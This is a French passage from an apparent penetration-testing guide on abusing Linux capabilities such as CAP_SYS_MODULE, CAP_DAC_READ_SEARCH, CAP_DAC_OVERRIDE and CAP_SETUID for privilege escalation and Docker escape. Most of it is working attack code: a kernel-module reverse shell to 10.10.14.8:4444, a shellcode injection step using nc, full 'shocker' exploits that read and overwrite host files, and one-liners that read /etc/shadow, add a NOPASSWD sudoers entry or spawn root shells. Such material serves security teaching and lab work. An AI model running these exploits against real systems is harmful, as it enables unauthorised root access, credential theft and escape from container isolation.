> [!WARNING]
> Si vous obtenez l’erreur « No symbol "system" in current context. », consultez l’exemple précédent qui montre comment charger un shellcode dans un programme via gdb.

**Exemple avec environnement (évasion de Docker) - Injection de shellcode**

Vous pouvez vérifier les capacités activées dans le conteneur Docker à l’aide de la commande suivante :

```bash
capsh --print
Current: = cap_chown,cap_dac_override,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_chroot,cap_sys_ptrace,cap_mknod,cap_audit_write,cap_setfcap+ep
Bounding set =cap_chown,cap_dac_override,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_chroot,cap_sys_ptrace,cap_mknod,cap_audit_write,cap_setfcap
Securebits: 00/0x0/1'b0
 secure-noroot: no (unlocked)
 secure-no-suid-fixup: no (unlocked)
 secure-keep-caps: no (unlocked)
uid=0(root)
gid=0(root)
groups=0(root
```

Lister les **processus** en cours d’exécution sur l’**hôte** `ps -eaf`

1. Obtenir l’**architecture** `uname -m`
2. Trouver un **shellcode** pour l’architecture ([https://www.exploit-db.com/exploits/41128](https://www.exploit-db.com/exploits/41128))
3. Trouver un **programme** pour **injecter** le **shellcode** dans la mémoire d’un processus ([https://github.com/0x00pf/0x00sec_code/blob/master/mem_inject/infect.c](https://github.com/0x00pf/0x00sec_code/blob/master/mem_inject/infect.c))
4. **Modifier** le **shellcode** dans le programme et le **compiler** `gcc inject.c -o inject`
5. L’**injecter** et récupérer votre **shell** : `./inject 299; nc 172.17.0.1 5600`

## CAP_SYS_MODULE

**[`CAP_SYS_MODULE`](https://man7.org/linux/man-pages/man7/capabilities.7.html)** permet à un processus de **charger et décharger des modules du noyau (`init_module(2)`, `finit_module(2)` et appels système `delete_module(2)`)**, offrant un accès direct aux opérations fondamentales du noyau. Cette capacité présente des risques critiques pour la sécurité, car le chargement d’un module peut modifier le comportement du noyau et compromettre les frontières d’isolation.<sup>[[6]](#references)[[14]](#references)</sup>
Dans un conteneur Linux ordinaire exécuté avec les privilèges root, cela cible le **noyau de l’hôte partagé** et constitue donc une évasion directe. La capacité doit être effective dans l’espace de noms utilisateur initial, car le chargement des modules n’est pas isolé par espace de noms. Un environnement d’exécution utilisant un noyau en espace utilisateur ou une isolation par machine virtuelle, tel que gVisor, Kata ou Hyper-V, modifie la frontière du noyau à laquelle il est possible d’accéder. Le chargement de modules peut néanmoins être bloqué par `modules_disabled`, le verrouillage du noyau, l’application des signatures, seccomp ou un LSM.<sup>[[14]](#references)</sup>

**Exemple avec un binaire**

Dans l’exemple suivant, le binaire **`python`** dispose de cette capacité.

```bash
getcap -r / 2>/dev/null
/usr/bin/python2.7 = cap_sys_module+ep
```

Par défaut, la commande **`modprobe`** recherche les fichiers de liste des dépendances et de correspondance dans le répertoire **`/lib/modules/$(uname -r)`**.\
Pour exploiter cela, créons un faux dossier **lib/modules** :

```bash
mkdir lib/modules -p
cp -a /lib/modules/5.0.0-20-generic/ lib/modules/$(uname -r)
```

Ensuite, **compilez le module du noyau (vous trouverez deux exemples ci-dessous) et copiez-le** dans ce dossier :

```bash
cp reverse-shell.ko lib/modules/$(uname -r)/
```

Enfin, exécutez le code Python nécessaire pour charger ce module du noyau :

```python
import kmod
km = kmod.Kmod()
km.set_mod_dir("/path/to/fake/lib/modules/5.0.0-20-generic/")
km.modprobe("reverse-shell")
```

**Deuxième exemple avec un binaire**

Dans l’exemple suivant, le binaire **`kmod`** dispose de cette capacité.

```bash
getcap -r / 2>/dev/null
/bin/kmod = cap_sys_module+ep
```

Cela signifie qu'il est possible d'utiliser la commande **`insmod`** pour insérer un module du noyau. Suivez l'exemple ci-dessous pour obtenir un **shell inversé** en abusant de ce privilège.

**Exemple avec environnement (évasion de conteneur Docker)**

Vous pouvez vérifier les capacités activées dans le conteneur Docker à l'aide de la commande suivante :

```bash
capsh --print
Current: = cap_chown,cap_dac_override,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_module,cap_sys_chroot,cap_mknod,cap_audit_write,cap_setfcap+ep
Bounding set =cap_chown,cap_dac_override,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_module,cap_sys_chroot,cap_mknod,cap_audit_write,cap_setfcap
Securebits: 00/0x0/1'b0
 secure-noroot: no (unlocked)
 secure-no-suid-fixup: no (unlocked)
 secure-keep-caps: no (unlocked)
uid=0(root)
gid=0(root)
groups=0(root)
```

Dans la sortie précédente, vous pouvez voir que la capacité **SYS_MODULE** est activée.<sup>[[14]](#references)</sup>

**Créez** le **module du noyau** qui va exécuter un shell inversé, ainsi que le **Makefile** pour le **compiler** :

```c:reverse-shell.c
#include <linux/kmod.h>
#include <linux/module.h>
MODULE_LICENSE("GPL");
MODULE_AUTHOR("AttackDefense");
MODULE_DESCRIPTION("LKM reverse shell module");
MODULE_VERSION("1.0");

char* argv[] = {"/bin/bash","-c","bash -i >& /dev/tcp/10.10.14.8/4444 0>&1", NULL};
static char* envp[] = {"PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin", NULL };

// call_usermodehelper function is used to create user mode processes from kernel space
static int __init reverse_shell_init(void) {
    return call_usermodehelper(argv[0], argv, envp, UMH_WAIT_EXEC);
}

static void __exit reverse_shell_exit(void) {
    printk(KERN_INFO "Exiting\n");
}

module_init(reverse_shell_init);
module_exit(reverse_shell_exit);
```

```bash:Makefile
obj-m +=reverse-shell.o

all:
    make -C /lib/modules/$(shell uname -r)/build M=$(PWD) modules

clean:
    make -C /lib/modules/$(shell uname -r)/build M=$(PWD) clean
```

> [!WARNING]
> Le caractère blanc avant chaque mot de la commande make dans le Makefile **doit être une tabulation, et non des espaces**!

Exécutez `make` pour le compiler.

```bash
Make[1]: *** /lib/modules/5.10.0-kali7-amd64/build: No such file or directory.  Stop.

sudo apt update
sudo apt full-upgrade
```

Enfin, démarrez `nc` dans un shell, puis **chargez le module** depuis un autre shell : vous récupérerez le shell dans le processus nc :

```bash
#Shell 1
nc -lvnp 4444

#Shell 2
insmod reverse-shell.ko #Launch the reverse shell
```

**Le code de cette technique a été repris du laboratoire « Abusing SYS_MODULE Capability » de** [**https://www.pentesteracademy.com/**](https://www.pentesteracademy.com).<sup>[[1]](#references)</sup>

Un autre exemple de cette technique est disponible [https://www.cyberark.com/resources/threat-research-blog/how-i-hacked-play-with-docker-and-remotely-ran-code-on-the-host](https://www.cyberark.com/resources/threat-research-blog/how-i-hacked-play-with-docker-and-remotely-ran-code-on-the-host)

## CAP_DAC_READ_SEARCH

[**CAP_DAC_READ_SEARCH**](https://man7.org/linux/man-pages/man7/capabilities.7.html) permet à un processus de **contourner les permissions de lecture des fichiers ainsi que les permissions de lecture et d'exécution des répertoires**. Elle autorise également `open_by_handle_at(2)`, qui interprète un descripteur de fichier valide par rapport à un descripteur de fichier de montage pour le même système de fichiers monté. Cela n'expose pas automatiquement tous les fichiers situés hors de l'espace de noms de montage du processus. Pour s'évader à l'aide de descripteurs de fichiers, il faut également une référence à un système de fichiers pertinent sur l'hôte, des descripteurs valides ou pouvant être découverts, un système de fichiers et une disposition de stockage compatibles, et l'absence de blocage par l'environnement d'exécution ou le LSM. L'ancienne technique Docker « Shocker » a démontré une telle combinaison dans certaines configurations vulnérables, comme l'analyse [ici](https://medium.com/@fun_cuddles/docker-breakout-exploit-analysis-a274fff0e6b3).<sup>[[12]](#references)[[13]](#references)[[14]](#references)</sup>
**Cela signifie que vous pouvez contourner les contrôles de permission de lecture des fichiers et de lecture/d'exécution des répertoires**.<sup>[[14]](#references)</sup>

Pour un **exécutable personnalisé** doté de cette capacité, examinez ce qu'il lit et ce qu'il renvoie à son appelant. Un utilitaire d'analyse de fichiers qui accepte un chemin protégé choisi par l'appelant et une longueur de préfixe également choisie par celui-ci, puis révèle le condensat complet de ce préfixe, peut servir d'oracle de lecture de fichiers : après avoir récupéré les `n-1` premiers octets, comparez les condensats candidats pour chaque octet suivant possible avec le condensat renvoyé par l'utilitaire pour une longueur de `n`. Cela ne dépend ni de la découverte d'une collision cryptographique ni spécifiquement de MD5, mais de requêtes répétées avec des longueurs choisies et de condensats visibles et déterministes. Un condensat du fichier entier sans contrôle du préfixe ne permet pas d'établir la même méthode. Vérifiez que l'appelant peut exécuter l'utilitaire, que la capacité associée au fichier devient effective, que le chemin choisi est accessible dans son espace de noms de montage et que le comportement d'entrée/sortie existe réellement. N'exécutez pas un utilitaire privilégié inconnu dans le seul but de tester cette possibilité lors d'une énumération passive.

**Exemple avec un binaire**

Le binaire peut lire les fichiers accessibles dans ses espaces de noms. Ainsi, si un fichier comme `tar` dispose de cette capacité, il peut lire le fichier shadow :

```bash
cd /etc
tar -czf /tmp/shadow.tar.gz shadow #Compress show file in /tmp
cd /tmp
tar -cxf shadow.tar.gz
```

**Exemple avec le binaire 2**

Dans ce cas, supposons que le binaire **`python`** dispose de cette capacité. Pour lister les fichiers à la racine, vous pouvez exécuter :

```python
import os
for r, d, f in os.walk('/root'):
    for filename in f:
        print(filename)
```

Et pour lire un fichier, vous pouvez exécuter :

```python
print(open("/etc/shadow", "r").read())
```

**Exemple dans un environnement (évasion de Docker)**

Vous pouvez vérifier les capacités activées dans le conteneur Docker à l’aide de `capsh --print`.<sup>[[14]](#references)[[26]](#references)</sup>

```
capsh --print
Current: = cap_chown,cap_dac_override,cap_dac_read_search,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_chroot,cap_mknod,cap_audit_write,cap_setfcap+ep
Bounding set =cap_chown,cap_dac_override,cap_dac_read_search,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_chroot,cap_mknod,cap_audit_write,cap_setfcap
Securebits: 00/0x0/1'b0
 secure-noroot: no (unlocked)
 secure-no-suid-fixup: no (unlocked)
 secure-keep-caps: no (unlocked)
uid=0(root)
gid=0(root)
groups=0(root)
```

Dans la sortie précédente, vous pouvez voir que la capacité **DAC_READ_SEARCH** est activée. Elle contourne les contrôles DAC de lecture et de recherche et autorise `open_by_handle_at(2)` ; à elle seule, elle ne permet pas de déboguer un processus.<sup>[[14]](#references)</sup>

Vous pouvez découvrir le fonctionnement de l’exploit suivant dans [https://medium.com/@fun_cuddles/docker-breakout-exploit-analysis-a274fff0e6b3](https://medium.com/@fun_cuddles/docker-breakout-exploit-analysis-a274fff0e6b3), mais en bref, **CAP_DAC_READ_SEARCH** permet de parcourir le système de fichiers sans contrôle des permissions et autorise `open_by_handle_at(2)` ; cela peut exposer les fichiers ouverts par d’autres processus lorsque les espaces de noms et les montages concernés sont accessibles.<sup>[[13]](#references)[[14]](#references)</sup>

L’exploit d’origine, qui exploite ces permissions pour lire des fichiers depuis l’hôte, se trouve ici : [http://stealth.openwall.net/xSports/shocker.c](http://stealth.openwall.net/xSports/shocker.c) ; la version suivante est une **version modifiée qui permet de passer le fichier à lire en premier argument et d’enregistrer le résultat dans un fichier**.<sup>[[12]](#references)</sup>

```c
#include <stdio.h>
#include <sys/types.h>
#include <sys/stat.h>
#include <fcntl.h>
#include <errno.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <dirent.h>
#include <stdint.h>

// gcc shocker.c -o shocker
// ./socker /etc/shadow shadow #Read /etc/shadow from host and save result in shadow file in current dir

struct my_file_handle {
    unsigned int handle_bytes;
    int handle_type;
    unsigned char f_handle[8];
};

void die(const char *msg)
{
    perror(msg);
    exit(errno);
}

void dump_handle(const struct my_file_handle *h)
{
    fprintf(stderr,"[*] #=%d, %d, char nh[] = {", h->handle_bytes,
    h->handle_type);
    for (int i = 0; i < h->handle_bytes; ++i) {
        fprintf(stderr,"0x%02x", h->f_handle[i]);
        if ((i + 1) % 20 == 0)
        fprintf(stderr,"\n");
        if (i < h->handle_bytes - 1)
        fprintf(stderr,", ");
    }
    fprintf(stderr,"};\n");
}

int find_handle(int bfd, const char *path, const struct my_file_handle *ih, struct my_file_handle
*oh)
{
    int fd;
    uint32_t ino = 0;
    struct my_file_handle outh = {
    .handle_bytes = 8,
    .handle_type = 1
    };
    DIR *dir = NULL;
    struct dirent *de = NULL;
    path = strchr(path, '/');
    // recursion stops if path has been resolved
    if (!path) {
        memcpy(oh->f_handle, ih->f_handle, sizeof(oh->f_handle));
        oh->handle_type = 1;
        oh->handle_bytes = 8;
        return 1;
    }

    ++path;
    fprintf(stderr, "[*] Resolving '%s'\n", path);
    if ((fd = open_by_handle_at(bfd, (struct file_handle *)ih, O_RDONLY)) < 0)
        die("[-] open_by_handle_at");
    if ((dir = fdopendir(fd)) == NULL)
        die("[-] fdopendir");
    for (;;) {
        de = readdir(dir);
        if (!de)
        break;
        fprintf(stderr, "[*] Found %s\n", de->d_name);
        if (strncmp(de->d_name, path, strlen(de->d_name)) == 0) {
            fprintf(stderr, "[+] Match: %s ino=%d\n", de->d_name, (int)de->d_ino);
            ino = de->d_ino;
            break;
        }
    }

    fprintf(stderr, "[*] Brute forcing remaining 32bit. This can take a while...\n");
    if (de) {
        for (uint32_t i = 0; i < 0xffffffff; ++i) {
            outh.handle_bytes = 8;
            outh.handle_type = 1;
            memcpy(outh.f_handle, &ino, sizeof(ino));
            memcpy(outh.f_handle + 4, &i, sizeof(i));
            if ((i % (1<<20)) == 0)
                fprintf(stderr, "[*] (%s) Trying: 0x%08x\n", de->d_name, i);
            if (open_by_handle_at(bfd, (struct file_handle *)&outh, 0) > 0) {
                closedir(dir);
                close(fd);
                dump_handle(&outh);
                return find_handle(bfd, path, &outh, oh);
            }
        }
    }
    closedir(dir);
    close(fd);
    return 0;
}


int main(int argc,char* argv[] )
{
    char buf[0x1000];
    int fd1, fd2;
    struct my_file_handle h;
    struct my_file_handle root_h = {
        .handle_bytes = 8,
        .handle_type = 1,
        .f_handle = {0x02, 0, 0, 0, 0, 0, 0, 0}
    };

    fprintf(stderr, "[***] docker VMM-container breakout Po(C) 2014 [***]\n"
    "[***] The tea from the 90's kicks your sekurity again. [***]\n"
    "[***] If you have pending sec consulting, I'll happily [***]\n"
    "[***] forward to my friends who drink secury-tea too! [***]\n\n<enter>\n");

    read(0, buf, 1);

    // get a FS reference from something mounted in from outside
    if ((fd1 = open("/etc/hostname", O_RDONLY)) < 0)
        die("[-] open");

    if (find_handle(fd1, argv[1], &root_h, &h) <= 0)
        die("[-] Cannot find valid handle!");

    fprintf(stderr, "[!] Got a final handle!\n");
    dump_handle(&h);

    if ((fd2 = open_by_handle_at(fd1, (struct file_handle *)&h, O_RDONLY)) < 0)
        die("[-] open_by_handle");

    memset(buf, 0, sizeof(buf));
    if (read(fd2, buf, sizeof(buf) - 1) < 0)
        die("[-] read");

    printf("Success!!\n");

    FILE *fptr;
    fptr = fopen(argv[2], "w");
    fprintf(fptr,"%s", buf);
    fclose(fptr);

    close(fd2); close(fd1);

    return 0;
}
```

> [!WARNING]
> L’exploit doit trouver un pointeur vers un élément monté sur l’hôte. L’exploit d’origine utilisait le fichier /.dockerinit, tandis que cette version modifiée utilise /etc/hostname. Si l’exploit ne fonctionne pas, vous devrez peut-être définir un autre fichier. Pour trouver un fichier monté sur l’hôte, exécutez simplement la commande mount :

![CAP SYS MODULE - CAP DAC READ SEARCH : L’exploit doit trouver un pointeur vers un élément monté sur l’hôte. L’exploit d’origine utilisait le fichier /.dockerinit, tandis que cette version modifiée utilise...](<../../images/image (407) (1).png>)

**Le code de cette technique a été copié du laboratoire « Abusing DAC_READ_SEARCH Capability » de** [**https://www.pentesteracademy.com/**](https://www.pentesteracademy.com).<sup>[[1]](#references)</sup>


## CAP_DAC_OVERRIDE

**Cette capacité contourne les contrôles des permissions de lecture et d’écriture des fichiers, ainsi que la plupart des contrôles d’exécution** ; l’exécution d’un fichier ordinaire nécessite toujours qu’au moins un bit d’exécution soit défini. Elle ne contourne pas un montage en lecture seule, un état immuable ni un refus d’un LSM.<sup>[[14]](#references)</sup>

Recherchez les fichiers qui deviennent lisibles ou modifiables grâce à l’appartenance à un groupe privilégié ; les cibles utiles dépendent du propriétaire et des bits de mode de la cible.<sup>[[14]](#references)</sup>

**Exemple avec un binaire**

Dans cet exemple, vim dispose de cette capacité, ce qui vous permet de modifier n’importe quel fichier, comme _passwd_, _sudoers_ ou _shadow_ :

```bash
getcap -r / 2>/dev/null
/usr/bin/vim = cap_dac_override+ep

vim /etc/sudoers #To overwrite it
```

**Exemple avec le binaire 2**

Dans cet exemple, le binaire **`python`** dispose de cette capacité. Vous pouvez utiliser Python pour remplacer le contenu de n’importe quel fichier :

```python
file=open("/etc/sudoers","a")
file.write("yourusername ALL=(ALL) NOPASSWD:ALL")
file.close()
```

**Exemple avec environnement + CAP_DAC_READ_SEARCH (évasion de Docker)**

`CAP_DAC_READ_SEARCH` autorise `open_by_handle_at(2)`, mais ne contourne **pas** les contrôles des permissions d’écriture. L’écriture via un handle résolu nécessite également un accès en écriture pour l’UID/GID effectif du système de fichiers du processus ou via une ACL, ou bien `CAP_DAC_OVERRIDE`. La référence au système de fichiers de l’hôte, les handles de fichiers pris en charge, le montage inscriptible et les règles du moteur d’exécution/LSM doivent également autoriser l’opération. Vérifiez les capacités effectives et l’identité ; aucune capacité à elle seule ne prouve que la cible sur l’hôte est accessible en écriture. Voir [capabilities(7)](https://man7.org/linux/man-pages/man7/capabilities.7.html) et [open_by_handle_at(2)](https://man7.org/linux/man-pages/man2/open_by_handle_at.2.html).<sup>[[14]](#references)[[26]](#references)</sup>

Tout d’abord, lisez la section précédente qui [**exploite la capacité DAC_READ_SEARCH pour lire des fichiers arbitraires**](linux-capabilities.md#cap_dac_read_search) de l’hôte, puis **compilez** l’exploit.\
L’exemple historique suivant tente d’ouvrir un fichier résolu avec `O_RDWR` ; il ne réussit que si les conditions préalables liées au système de fichiers et aux permissions d’écriture sont réunies :

```c
#include <stdio.h>
#include <sys/types.h>
#include <sys/stat.h>
#include <fcntl.h>
#include <errno.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <dirent.h>
#include <stdint.h>

// gcc shocker_write.c -o shocker_write
// ./shocker_write /etc/passwd passwd

struct my_file_handle {
  unsigned int handle_bytes;
  int handle_type;
  unsigned char f_handle[8];
};
void die(const char * msg) {
  perror(msg);
  exit(errno);
}
void dump_handle(const struct my_file_handle * h) {
  fprintf(stderr, "[*] #=%d, %d, char nh[] = {", h -> handle_bytes,
    h -> handle_type);
  for (int i = 0; i < h -> handle_bytes; ++i) {
    fprintf(stderr, "0x%02x", h -> f_handle[i]);
    if ((i + 1) % 20 == 0)
      fprintf(stderr, "\n");
    if (i < h -> handle_bytes - 1)
      fprintf(stderr, ", ");
  }
  fprintf(stderr, "};\n");
}
int find_handle(int bfd, const char *path, const struct my_file_handle *ih, struct my_file_handle *oh)
{
  int fd;
  uint32_t ino = 0;
  struct my_file_handle outh = {
    .handle_bytes = 8,
    .handle_type = 1
  };
  DIR * dir = NULL;
  struct dirent * de = NULL;
  path = strchr(path, '/');
  // recursion stops if path has been resolved
  if (!path) {
    memcpy(oh -> f_handle, ih -> f_handle, sizeof(oh -> f_handle));
    oh -> handle_type = 1;
    oh -> handle_bytes = 8;
    return 1;
  }
  ++path;
  fprintf(stderr, "[*] Resolving '%s'\n", path);
  if ((fd = open_by_handle_at(bfd, (struct file_handle * ) ih, O_RDONLY)) < 0)
    die("[-] open_by_handle_at");
  if ((dir = fdopendir(fd)) == NULL)
    die("[-] fdopendir");
  for (;;) {
    de = readdir(dir);
    if (!de)
      break;
    fprintf(stderr, "[*] Found %s\n", de -> d_name);
    if (strncmp(de -> d_name, path, strlen(de -> d_name)) == 0) {
      fprintf(stderr, "[+] Match: %s ino=%d\n", de -> d_name, (int) de -> d_ino);
      ino = de -> d_ino;
      break;
    }
  }
  fprintf(stderr, "[*] Brute forcing remaining 32bit. This can take a while...\n");
  if (de) {
    for (uint32_t i = 0; i < 0xffffffff; ++i) {
      outh.handle_bytes = 8;
      outh.handle_type = 1;
      memcpy(outh.f_handle, & ino, sizeof(ino));
      memcpy(outh.f_handle + 4, & i, sizeof(i));
      if ((i % (1 << 20)) == 0)
        fprintf(stderr, "[*] (%s) Trying: 0x%08x\n", de -> d_name, i);
      if (open_by_handle_at(bfd, (struct file_handle * ) & outh, 0) > 0) {
        closedir(dir);
        close(fd);
        dump_handle( & outh);
        return find_handle(bfd, path, & outh, oh);
      }
    }
  }
  closedir(dir);
  close(fd);
  return 0;
}
int main(int argc, char * argv[]) {
  char buf[0x1000];
  int fd1, fd2;
  struct my_file_handle h;
  struct my_file_handle root_h = {
    .handle_bytes = 8,
    .handle_type = 1,
    .f_handle = {
      0x02,
      0,
      0,
      0,
      0,
      0,
      0,
      0
    }
  };
  fprintf(stderr, "[***] docker VMM-container breakout Po(C) 2014 [***]\n"
    "[***] The tea from the 90's kicks your sekurity again. [***]\n"
    "[***] If you have pending sec consulting, I'll happily [***]\n"
    "[***] forward to my friends who drink secury-tea too! [***]\n\n<enter>\n");
  read(0, buf, 1);
  // get a FS reference from something mounted in from outside
  if ((fd1 = open("/etc/hostname", O_RDONLY)) < 0)
    die("[-] open");
  if (find_handle(fd1, argv[1], & root_h, & h) <= 0)
    die("[-] Cannot find valid handle!");
  fprintf(stderr, "[!] Got a final handle!\n");
  dump_handle( & h);
  if ((fd2 = open_by_handle_at(fd1, (struct file_handle * ) & h, O_RDWR)) < 0)
    die("[-] open_by_handle");
  char * line = NULL;
  size_t len = 0;
  FILE * fptr;
  ssize_t read;
  fptr = fopen(argv[2], "r");
  while ((read = getline( & line, & len, fptr)) != -1) {
    write(fd2, line, read);
  }
  printf("Success!!\n");
  close(fd2);
  close(fd1);
  return 0;
}
```

Pour vous échapper du conteneur Docker, vous pourriez **télécharger** les fichiers `/etc/shadow` et `/etc/passwd` de l’hôte, y **ajouter** un **nouvel utilisateur**, et utiliser **`shocker_write`** pour les écraser. Ensuite, **accéder** au système via **ssh**.

**Le code de cette technique a été copié du laboratoire « Abusing DAC_OVERRIDE Capability » de** [**https://www.pentesteracademy.com**](https://www.pentesteracademy.com).<sup>[[1]](#references)</sup>

## CAP_CHOWN

**Cette capacité permet à un processus de modifier le propriétaire des fichiers**.<sup>[[14]](#references)</sup>

**Exemple avec un binaire**

Supposons que le binaire **`python`** dispose de cette capacité ; vous pouvez modifier le propriétaire d’un fichier comme **`shadow`**, puis utiliser l’accès ainsi obtenu pour le modifier si les autres permissions le permettent :

```bash
python -c 'import os;os.chown("/etc/shadow",1000,1000)'
```

Ou avec le binaire **`ruby`** doté de cette capacité :

```bash
ruby -e 'require "fileutils"; FileUtils.chown(1000, 1000, "/etc/shadow")'
```

## CAP_FOWNER

**Cette capacité contourne les contrôles de propriété pour de nombreuses opérations sur les fichiers, notamment la modification des permissions**.<sup>[[14]](#references)</sup>

**Exemple avec un binaire**

Si Python dispose de cette capacité, vous pouvez modifier les permissions du fichier shadow, **changer le mot de passe root** et faire monter vos privilèges :

```bash
python -c 'import os; os.chmod("/etc/shadow", 0o666)'
```

### CAP_SETUID

**Cette capacité permet à un processus de modifier son identifiant utilisateur effectif, sous réserve des règles relatives aux identifiants et aux capacités appliquées par le noyau**.<sup>[[14]](#references)</sup>

**Exemple avec un binaire**

Si Python dispose de cette **capacité**, vous pouvez facilement l’exploiter pour faire monter vos privilèges jusqu’à root :

```python
import os
os.setuid(0)
os.system("/bin/bash")
```

**Autre méthode :**

```python
import os
import prctl
#add the capability to the effective set
prctl.cap_effective.setuid = True
os.setuid(0)
os.system("/bin/bash")
```

Pour un exécutable **personnalisé** doté de la capacité effective `CAP_SETUID`, examinez le chemin de code accessible au lieu de supposer que la capacité suffit à obtenir un shell. Du texte contrôlé par l’appelant, transmis comme *chaîne de format* à [`printf`](https://man7.org/linux/man-pages/man3/printf.3.html), peut exposer ou modifier la mémoire du processus ; une transition de privilèges utile dépend néanmoins d’un appel vulnérable, d’une entrée contrôlable et d’une action ultérieure à `setuid(0)`. Si cette action lance un utilitaire externe par son nom, vérifiez l’identité effective au moment du lancement, la valeur réelle de `PATH`, et si un répertoire recherché auparavant est accessible en écriture et traversable par l’appelant. Une capacité de fichier inactive, `no_new_privs`, un chemin fixe vers un utilitaire de confiance ou une branche inaccessible change le résultat. Examinez le binaire ou les sources disponibles hors ligne ; ne lancez pas d’utilitaire privilégié suspect pendant un inventaire de routine.

## CAP_SETGID

**Cette capacité permet à un processus de modifier son identifiant de groupe effectif, sous réserve des règles relatives aux identifiants et aux capacités appliquées par le noyau**.<sup>[[14]](#references)</sup>

Il existe de nombreux fichiers que vous pouvez **écraser pour élever vos privilèges** ; [**vous trouverez des idées ici**](../processes-crontab-systemd-dbus/payloads-to-execute.md#overwriting-a-file-to-escalate-privileges).

**Exemple avec un binaire**

Dans ce cas, recherchez les fichiers intéressants qu’un groupe peut lire, car vous pouvez usurper l’identité de n’importe quel groupe :

```bash
#Find every file writable by a group
find / -perm /g=w -exec ls -lLd {} \; 2>/dev/null
#Find every file writable by a group in /etc with a maxpath of 1
find /etc -maxdepth 1 -perm /g=w -exec ls -lLd {} \; 2>/dev/null
#Find every file readable by a group in /etc with a maxpath of 1
find /etc -maxdepth 1 -perm /g=r -exec ls -lLd {} \; 2>/dev/null
```

Une fois que vous avez trouvé un fichier dont vous pouvez abuser (en le lisant ou en l’écrivant) pour élever vos privilèges, vous pouvez **obtenir un shell en usurpant l’identité du groupe intéressant** avec :

```python
import os
os.setgid(42)
os.system("/bin/bash")
```

Dans ce cas, l’identité du groupe shadow a été usurpée ; vous pouvez donc lire le fichier `/etc/shadow` :

```bash
cat /etc/shadow
```

### <span class="translation-source-anchor" id="combined-chain-cap_setgid--cap_chown"></span>Chaîne combinée : CAP_SETGID + CAP_CHOWN

Lorsque les deux capacités sont disponibles dans le même programme auxiliaire, une chaîne pratique consiste à :

1. Basculer l’EGID sur `shadow` (ou un autre groupe privilégié).
2. Utiliser `chown` sur `/etc/shadow` pour définir votre UID tout en conservant le groupe `shadow`.
3. Lire un hachage cible, puis le casser ou pivoter.

```python
import os

# Replace values with real IDs from `id` / `getent group shadow`
LAB_UID = 1000
SHADOW_GID = 42

os.setgid(SHADOW_GID)
os.chown("/etc/shadow", LAB_UID, SHADOW_GID)
os.system("grep '^root:' /etc/shadow > /tmp/root.hash")
```

Cela évite d’avoir besoin directement des privilèges root complets et suffit souvent pour pivoter en réutilisant des identifiants.

Si **docker** est installé, vous pouvez **usurper l’identité** du **groupe docker** et en abuser pour communiquer avec le [**socket Docker** et élever vos privilèges](#writable-docker-socket).

## CAP_SETFCAP

**Cette capacité permet à un processus de définir des capacités sur des fichiers**.<sup>[[14]](#references)</sup>

**Exemple avec un binaire**

Si Python dispose de cette **capacité**, vous pouvez facilement en abuser pour élever vos privilèges et obtenir les privilèges root :

```python:setcapability.py
import ctypes, sys

#Load needed library
#You can find which library you need to load checking the libraries of local setcap binary
# ldd /sbin/setcap
libcap = ctypes.cdll.LoadLibrary("libcap.so.2")

libcap.cap_from_text.argtypes = [ctypes.c_char_p]
libcap.cap_from_text.restype = ctypes.c_void_p
libcap.cap_set_file.argtypes = [ctypes.c_char_p,ctypes.c_void_p]

#Give setuid cap to the binary
cap = 'cap_setuid+ep'
path = sys.argv[1]
print(path)
cap_t = libcap.cap_from_text(cap)
status = libcap.cap_set_file(path,cap_t)

if(status == 0):
    print (cap + " was successfully added to " + path)
```

```bash
python setcapability.py /usr/bin/python2.7
```

> [!WARNING]
> Un nouvel ensemble de capacités défini sur un fichier remplace l’ensemble précédent ; si le programme auxiliaire est ensuite exécuté avec uniquement les nouvelles capacités, il risque de ne plus conserver `CAP_SETFCAP` pour modifier un autre fichier.<sup>[[14]](#references)[[25]](#references)</sup>

Une fois que vous disposez de la [capacité SETUID](linux-capabilities.md#cap_setuid), consultez la section correspondante pour découvrir comment élever vos privilèges.

**Exemple avec un environnement (évasion de Docker)**

L’ensemble de capacités par défaut documenté pour Docker inclut **CAP_SETFCAP**, mais l’ensemble réel dépend de la configuration du moteur d’exécution.<sup>[[19]](#references)</sup>
Vous pouvez examiner les capacités du processus avec :

```bash
cat /proc/`pidof bash`/status | grep Cap
CapInh: 00000000a80425fb
CapPrm: 00000000a80425fb
CapEff: 00000000a80425fb
CapBnd: 00000000a80425fb
CapAmb: 0000000000000000

capsh --decode=00000000a80425fb
0x00000000a80425fb=cap_chown,cap_dac_override,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_chroot,cap_mknod,cap_audit_write,cap_setfcap
```

Cette capacité permet d’écrire des capacités de fichier, mais elle ne confère pas à elle seule ces capacités au processus courant et ne contourne pas les règles relatives aux fichiers, à l’ensemble de capacités limites et aux espaces de noms qui s’appliquent lors de l’exécution du fichier.<sup>[[14]](#references)</sup>

```bash
getcap /usr/bin/gdb
/usr/bin/gdb = cap_sys_ptrace,cap_sys_admin+eip

setcap cap_sys_admin,cap_sys_ptrace+eip /usr/bin/gdb

/usr/bin/gdb
bash: /usr/bin/gdb: Operation not permitted
```

Les capacités autorisées du fichier sont limitées par l’ensemble de capacités limites du processus, et le bit effectif du fichier détermine si l’ensemble autorisé du fichier est ajouté à l’ensemble effectif du processus. C’est pourquoi l’ajout de capacités à un fichier ne rend pas automatiquement toutes les capacités demandées utilisables au moment de l’exécution.<sup>[[14]](#references)</sup>

## CAP_SYS_RAWIO

